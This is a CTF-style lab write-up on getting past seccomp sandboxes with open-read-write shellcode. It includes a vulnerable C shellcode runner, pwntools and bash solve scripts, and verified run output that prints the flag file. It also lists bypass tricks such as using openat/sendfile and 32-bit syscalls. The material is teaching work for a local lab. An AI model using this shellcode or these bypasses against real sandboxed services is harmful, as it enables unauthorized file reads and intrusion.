# seccomp sandboxes and ORW shellcode

> **Category:** PWN · Shellcode · **Difficulty:** Intermediate · **Owner:** P3 · **Lab demo:** `solves/s18_seccomp_orw.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Shellcode injection](../shellcode-injection/README.md) · [Sigreturn-oriented programming (SROP)](../srop/README.md)
> **Practice first:** exercise P18 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** seccomp filters allow only some system calls. With `execve` blocked a shell is impossible, but open/read/write is enough to print the flag file.
- **Objective:** Read the filter, then write shellcode (or a ROP chain) that uses only allowed syscalls.
- **Concepts:** seccomp-BPF, syscall numbers, ORW, `openat`/`sendfile` alternatives.
- **Typical difficulty:** Intermediate.

## Recognition

- `prctl(PR_SET_SECCOMP…)` or `seccomp_load` in the binary; `Bad system call` / exit 159 when you try a shell.
- Challenge text: sandbox, jail, 'no shell for you'.

## Prerequisites

- x86-64 syscall numbers: read 0, write 1, open 2, openat 257, sendfile 40, exit 60.
- Check whether the filter also checks the architecture (x32/i386 tricks).

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools `shellcraft` | Generate ORW/cat shellcode | `shellcraft -f raw amd64.linux.cat flag.txt </dev/null` |
| seccomp-tools | Dump the filter (Ruby gem; not run in this lab) | `seccomp-tools dump ./chall` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |
| pwntools | Drive the menu, pack addresses | `io.sendlineafter(b'> ', b'1')` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)

## Solving workflow

1. Dump or read the filter: allowed syscalls, arch check, argument checks.
2. Pick a combination: open+read+write, openat+sendfile, etc.
3. Build shellcode with shellcraft and end it with exit.
4. If the flag path is unknown, use `getdents64` to list directories (if allowed).

**If that fails:**
- open blocked → openat; write blocked → sendfile or writev.
- No arch check → switch to 32-bit syscalls (`int 0x80`) with different numbers.

## Worked example (verified in the local lab)

A shellcode runner that installs an allow-list (open, openat, read, write, sendfile, fstat, exit) before running your bytes.

Challenge files (`public/18/`): `18_seccomp_orw.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/18_seccomp_orw.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/18_seccomp_orw.c`_

```c
#include "common.h"
#include <stddef.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <linux/filter.h>
#include <linux/seccomp.h>
#include <linux/audit.h>
/* Shellcode runner with a seccomp allow-list: execve is blocked, but open/read/write are allowed,
   so the classic answer is open-read-write (ORW) shellcode that prints flag.txt. */
#define ALLOW(nr) BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, nr, 0, 1), BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW)
static void sandbox(void) {
    struct sock_filter f[] = {
        BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, arch)),
        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, AUDIT_ARCH_X86_64, 1, 0), BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL),
        BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, nr)),
        ALLOW(SYS_open), ALLOW(SYS_openat), ALLOW(SYS_read), ALLOW(SYS_write), ALLOW(SYS_sendfile),
        ALLOW(SYS_fstat), ALLOW(SYS_newfstatat), ALLOW(SYS_exit), ALLOW(SYS_exit_group),
        BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL),
    };
    struct sock_fprog prog = { .len = sizeof f / sizeof f[0], .filter = f };
    prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0);
    prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, &prog);
}
int main(void) {
    setup();
    void *code = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    puts("Sandboxed runner: allowed syscalls are open, openat, read, write, sendfile, fstat, exit.");
    printf("Shellcode (max 4096 bytes): ");
    read(0, code, 0x1000);
    sandbox();
    ((void (*)(void))code)();
    return 0;
}
```
<!-- END lab-source src/18_seccomp_orw.c -->

<!-- BEGIN demo-code s18 -->
_File: `challenges/pwn/scripts/lab/solves/s18_seccomp_orw.py`_

```python
"""18 seccomp + ORW: execve is killed by the filter, so the shellcode opens flag.txt, reads it and writes it
to stdout (open-read-write)."""
from common import start, step, show, done, find_flag
from pwn import asm, shellcraft

step("Try a normal /bin/sh shellcode first: the process dies from SIGSYS (seccomp kill)")
_, io = start("18")
io.sendafter(b"bytes): ", asm(shellcraft.sh()))
io.wait()
show("exit code", f"{io.poll()} (negative = killed by signal; -31 is SIGSYS)")
step("ORW shellcode: open('flag.txt') -> read(fd, rsp, 100) -> write(1, rsp, 100)")
sc = shellcraft.open("flag.txt") + shellcraft.read("rax", "rsp", 100) + shellcraft.write(1, "rsp", 100) + shellcraft.exit(0)
_, io = start("18")
io.sendafter(b"bytes): ", asm(sc))
out = io.recvall(timeout=3)
show("output", out)
done(find_flag(out))
```
<!-- END demo-code s18 -->

Output of the verified run:

<!-- BEGIN demo-output s18 -->
```text
$ python3 solves/s18_seccomp_orw.py
[*] Try a normal /bin/sh shellcode first: the process dies from SIGSYS (seccomp kill)
    exit code: -31 (negative = killed by signal; -31 is SIGSYS)
[*] ORW shellcode: open('flag.txt') -> read(fd, rsp, 100) -> write(1, rsp, 100)
    output: b'FLAG{open_read_write_no_shell_needed}\n\x00\x00\xd0\xfb\x15\x13\xfd\x7f\x00\x00\xca\xa1"\xc9\x94\x7f\x00\x00\x80\xfb\x15\x13\xfd\x7f\x00\x00X\xfc\x15\x13\xfd\x7f\x00\x00@\xa00Y\x01\x00\x00\x00!\xb50Y\xdeU\x00\x00X\xfc\x15\x13\xfd\x7f\x00\x00\xf6\x82\x07$'
[+] FLAG: FLAG{open_read_write_no_shell_needed}
```
<!-- END demo-output s18 -->

**Why it works:** `/bin/sh` shellcode is killed with SIGSYS; the ORW shellcode makes only allowed calls.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s18 -->
_File: `challenges/pwn/scripts/lab/solves/s18_seccomp_orw.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 18 seccomp ORW from a Kali terminal: pwntools' shellcraft CLI makes raw shellcode (give it </dev/null, it
# reads stdin otherwise). /bin/sh dies with SIGSYS (exit 159 = 128 + 31); 'cat' (open + sendfile) + exit passes.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=18; cd ../public/$N
shellcraft -f raw amd64.linux.sh </dev/null > /tmp/sh.bin
./chall < /tmp/sh.bin > /dev/null 2>&1 && rc=0 || rc=$?; echo "[*] /bin/sh shellcode: exit code $rc"
{ shellcraft -f raw amd64.linux.cat flag.txt; shellcraft -f raw amd64.linux.exit 0; } </dev/null > /tmp/cat.bin
echo "[*] cat + exit shellcode: $(stat -c %s /tmp/cat.bin) bytes"
./chall < /tmp/cat.bin | tee /tmp/o$N; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s18 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s18 -->
```text
$ bash solves/s18_seccomp_orw.sh
[*] /bin/sh shellcode: exit code 159
[*] cat + exit shellcode: 51 bytes
Sandboxed runner: allowed syscalls are open, openat, read, write, sendfile, fstat, exit.
Shellcode (max 4096 bytes): FLAG{open_read_write_no_shell_needed}

[+] FLAG: FLAG{open_read_write_no_shell_needed}

[stderr]
s18_seccomp_orw.sh: line 7:  2593 Bad system call         ./chall < /tmp/sh.bin > /dev/null 2>&1
```
<!-- END demo-kali-output s18 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Shellcode that crashes after printing (add exit; output may not flush otherwise).
- `shellcraft` CLI hanging: give it `</dev/null` in scripts.

### Advanced techniques and variations

- seccomp + ROP: ORW chain with libc gadgets.
- Side channels when write is blocked (timing or crash per bit).

## Quick reference

| Clue / situation | First action |
|---|---|
| Bad system call (159) | Read the filter, ORW |
| open blocked | openat (257) |
